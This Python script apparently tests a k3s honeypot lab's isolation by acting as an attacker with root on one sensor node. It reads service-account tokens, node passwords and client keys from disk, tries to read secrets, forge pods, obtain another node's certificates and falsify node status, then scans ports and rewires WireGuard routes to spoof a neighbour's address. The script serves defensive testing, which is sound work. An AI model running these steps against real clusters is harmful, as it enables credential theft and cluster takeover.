"""Actions of an attacker who is root on a sensor of the lab. Prints one JSON object {action: result}.

Usage: sensor_root.py OWN-NAME OTHER-NAME OTHER-POD      results: status code of the API, or open, refused, silent for a port
"""
import base64
import glob
import http.client
import json
import socket
import ssl
import subprocess
import sys

OWN, OTHER, POD = sys.argv[1:4]
AGENT = "/var/lib/rancher/k3s/agent/"
CONTROLLER, NEIGHBOUR = "10.99.0.1", "10.99.0.2"
API, HOLOSCOPE = "/api/v1", "/apis/holoscope.io/v1"


def token():
    """Token of the agent of Holoscope, from the files of the kubelet."""
    for path in glob.glob("/var/lib/kubelet/pods/*/volumes/kubernetes.io~projected/*/token"):
        with open(path) as f:
            text = f.read()
        part = text.split(".")[1]
        if json.loads(base64.urlsafe_b64decode(part + "=" * (-len(part) % 4)))["sub"].endswith(f":agent-{OWN}"):
            return text
    sys.exit("no token of the agent")


def ask(identity, method, path, body=None, kind="application/json", headers=None):
    context = ssl.create_default_context(cafile=AGENT + "server-ca.crt")
    headers = {"Content-Type": kind, **(headers or {})}
    if identity == "agent":
        headers["Authorization"] = f"Bearer {TOKEN}"
    else:
        context.load_cert_chain(f"{AGENT}client-{identity}.crt", f"{AGENT}client-{identity}.key")
    c = http.client.HTTPSConnection(CONTROLLER, 6443, context=context, timeout=10)
    c.request(method, path, body if isinstance(body, (str, bytes)) or body is None else json.dumps(body), headers)
    r = c.getresponse()
    return r.status, r.read()


def port(address, number):
    s = socket.socket()
    s.settimeout(1.5)
    try:
        s.connect((address, number))
        return "open"
    except ConnectionRefusedError:
        return "refused"
    except OSError:
        return "silent"
    finally:
        s.close()


TOKEN = token()
MERGE, STRATEGIC = "application/merge-patch+json", "application/strategic-merge-patch+json"
node = {"apiVersion": "v1", "kind": "Node", "metadata": {"name": "sensor-9"}}
pod = {"apiVersion": "v1", "kind": "Pod", "metadata": {"name": "x", "namespace": OTHER}, "spec": {
    "nodeName": OTHER, "containers": [{"name": "x", "image": "x"}]}}
owner = {"apiVersion": "v1", "kind": "Node", "name": OWN, "controller": True,
         "uid": json.loads(ask("kubelet", "GET", f"{API}/nodes/{OWN}")[1])["metadata"]["uid"]}
# A kubelet may create pods that stand for its static pods. This one claims to be a honeypot of the other sensor.
false_pod = {"apiVersion": "v1", "kind": "Pod", "metadata": {"name": "false", "namespace": OTHER, "labels": {"holoscope.io/experiment": "ssh"},
                                                             "annotations": {"kubernetes.io/config.mirror": "x"},
                                                             "ownerReferences": [owner]}, "spec": {
    "nodeName": OWN, "runtimeClassName": "gvisor", "automountServiceAccountToken": False, "enableServiceLinks": False,
    "securityContext": {"runAsNonRoot": True, "runAsUser": 999, "seccompProfile": {"type": "RuntimeDefault"}},
    "containers": [{"name": "x", "image": "x", "securityContext": {"allowPrivilegeEscalation": False, "capabilities": {"drop": ["ALL"]}}}]}}
no_brakes = {"spec": {"brakes": {"client": {"concurrent": 10000}}}}
failed = {"status": {"conditions": [{"type": "Ready", "status": "False", "reason": "x", "message": "x"}]}}
no_network = {"status": {"conditions": [{"type": "NetworkUnavailable", "status": "True", "reason": "x", "message": "x"}]}}
# The cluster deletes an object whose owner does not exist.
absent_owner = {"metadata": {"ownerReferences": [{"apiVersion": "v1", "kind": "Namespace", "name": "absent",
                                                  "uid": "00000000-0000-4000-8000-000000000001"}]}}
request = subprocess.run(["openssl", "req", "-new", "-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:P-256", "-nodes", "-keyout", "/dev/null",
                          "-subj", f"/O=system:nodes/CN=system:node:{OTHER}"], capture_output=True, text=True).stdout
with open("/etc/rancher/node/password") as f:
    password = f.read().strip()
as_other = {"K3s-Node-Name": OTHER, "K3s-Node-Password": password, "K3s-Node-IP": NEIGHBOUR}

attempts = {
    "read all secrets": ("kubelet", "GET", f"{API}/secrets"),
    "read the secrets of the cluster": ("kubelet", "GET", f"{API}/namespaces/kube-system/secrets"),
    "read a secret of the other sensor": ("kubelet", "GET", f"{API}/namespaces/{OTHER}/secrets/persona"),
    "read the files of the honeypots of the other sensor": ("kubelet", "GET", f"{API}/namespaces/{OTHER}/configmaps"),
    "read the experiments of the other sensor": ("kubelet", "GET", f"{HOLOSCOPE}/namespaces/{OTHER}/experiments"),
    "change brakes of its own": ("kubelet", "PATCH", f"{HOLOSCOPE}/namespaces/{OWN}/experiments/ssh", no_brakes, MERGE),
    "start a pod on the other sensor": ("kubelet", "POST", f"{API}/namespaces/{OTHER}/pods", pod),
    "place a false honeypot among those of the other sensor": ("kubelet", "POST", f"{API}/namespaces/{OTHER}/pods", false_pod),
    "add a sensor": ("kubelet", "POST", f"{API}/nodes", node),
    "change the other sensor": ("kubelet", "PATCH", f"{API}/nodes/{OTHER}", {"spec": {"unschedulable": True}}, MERGE),
    "run a command in a pod of the other sensor": ("kubelet", "POST", f"{API}/namespaces/{OTHER}/pods/{POD}/exec?command=id&stdout=1"),
    "read the output of a pod of the other sensor": ("kubelet", "GET", f"{API}/namespaces/{OTHER}/pods/{POD}/log"),
    "reach the kubelet of the other sensor": ("kubelet", "GET", f"{API}/nodes/{OTHER}/proxy/pods"),
    "get a token of the other agent": ("kubelet", "POST", f"{API}/namespaces/holoscope/serviceaccounts/agent-{OTHER}/token",
                                       {"apiVersion": "authentication.k8s.io/v1", "kind": "TokenRequest", "spec": {}}),
    "get the certificate of the other sensor": ("kubelet", "POST", "/v1-k3s/client-kubelet.crt", request, "text/plain", as_other),
    "get the server certificate of the other sensor": ("kubelet", "POST", "/v1-k3s/serving-kubelet.crt", request, "text/plain", as_other),
    "read the keys of the cluster": ("kubelet", "GET", "/v1-k3s/server-bootstrap"),
    "read the secrets with the shared account": ("k3s-controller", "GET", f"{API}/secrets"),
    "report the other sensor as failed": ("k3s-controller", "PATCH", f"{API}/nodes/{OTHER}/status", failed, STRATEGIC),
    "report the network of the other sensor as failed": ("k3s-controller", "PATCH", f"{API}/nodes/{OTHER}/status", no_network, STRATEGIC),
    "give the other sensor another address": ("k3s-controller", "PATCH", f"{API}/nodes/{OTHER}/status",
                                              {"status": {"addresses": [{"type": "InternalIP", "address": "10.99.0.3"}]}}, MERGE),
    "give the other sensor a label": ("k3s-controller", "PATCH", f"{API}/nodes/{OTHER}/status", {"metadata": {"labels": {"x": "y"}}}, MERGE),
    "give the other sensor an owner that does not exist": ("k3s-controller", "PATCH", f"{API}/nodes/{OTHER}/status", absent_owner, MERGE),
    "give the other sensor a finalizer": ("k3s-controller", "PATCH", f"{API}/nodes/{OTHER}/status",
                                          {"metadata": {"finalizers": ["example.org/held"]}}, MERGE),
    "give the other sensor an annotation": ("k3s-controller", "PATCH", f"{API}/nodes/{OTHER}/status",
                                            {"metadata": {"annotations": {"example.org/x": "y"}}}, MERGE),
    "read the pods of the other sensor with the agent": ("agent", "GET", f"{API}/namespaces/{OTHER}/pods"),
    "read secrets with the agent": ("agent", "GET", f"{API}/namespaces/{OWN}/secrets"),
    "change brakes of its own with the agent": ("agent", "PATCH", f"{HOLOSCOPE}/namespaces/{OWN}/experiments/ssh", no_brakes, MERGE),
    "report for the other sensor with the agent": ("agent", "PATCH", f"{HOLOSCOPE}/namespaces/{OTHER}/experiments/ssh/status",
                                                   {"status": {"state": "Refused"}}, MERGE),
}
out = {"refused": {}, "requests": {what: attempt[2] for what, attempt in attempts.items()}}
for what, attempt in attempts.items():
    code, body = ask(*attempt)
    try:
        body = json.loads(body).get("message", "")
    except ValueError:
        body = body.decode("latin1").strip()
    out["refused"][what] = [code, body[-160:]]

# The other sensor after the attempts: an accepted owner is on its node at once, before the cluster deletes the node.
code, body = ask("k3s-controller", "GET", f"{API}/nodes")
nodes = {n["metadata"]["name"]: n["metadata"] for n in json.loads(body)["items"]} if code == 200 else {}
out["owners of the other sensor"] = [o["name"] for o in nodes[OTHER].get("ownerReferences", [])] if OTHER in nodes else "no node"

# The cluster can store a request for a certificate.
csr = {"apiVersion": "certificates.k8s.io/v1", "kind": "CertificateSigningRequest", "metadata": {"name": "attack"}, "spec": {
    "request": base64.b64encode(request.encode()).decode(), "signerName": "kubernetes.io/kube-apiserver-client-kubelet", "usages": ["client auth"]}}
out["request for a certificate"] = ask("kubelet", "POST", "/apis/certificates.k8s.io/v1/certificatesigningrequests", csr)[0]

out["visible"] = {}
for what, path in {"sensors": f"{API}/nodes", "pods": f"{API}/pods", "namespaces": f"{API}/namespaces",
                   "network policies": "/apis/networking.k8s.io/v1/networkpolicies"}.items():
    code, body = ask("k3s-controller", "GET", path)
    out["visible"][what] = len(json.loads(body)["items"]) if code == 200 else code

out["controller"] = {n: port(CONTROLLER, n) for n in (22, 53, 80, 443, 2379, 2380, 6443, 6444, 7480, 10250, 10257, 10259)}
out["other sensor"] = {n: port(NEIGHBOUR, n) for n in (22, 6444, 10250)}
# The sensor changes its own tunnel: networks behind the controller, and the address of the other sensor.
subprocess.run("""peer=$(wg show control0 peers); wg set control0 peer $peer allowed-ips 0.0.0.0/0; ip route add 198.18.1.1/32 dev control0""",
               shell=True, check=True, capture_output=True)
out["behind the controller"] = {n: port("198.18.1.1", n) for n in (53, 5000, 7480)}
subprocess.run(f"ip addr add {NEIGHBOUR}/32 dev control0; ip route change {CONTROLLER} dev control0 src {NEIGHBOUR} || "
               f"ip route add {CONTROLLER} dev control0 src {NEIGHBOUR}", shell=True, capture_output=True)
out["with the address of the other sensor"] = port(CONTROLLER, 6443)
subprocess.run("systemctl restart wg-quick@control0; ip route del 198.18.1.1/32 dev control0", shell=True, capture_output=True)
print(json.dumps(out))
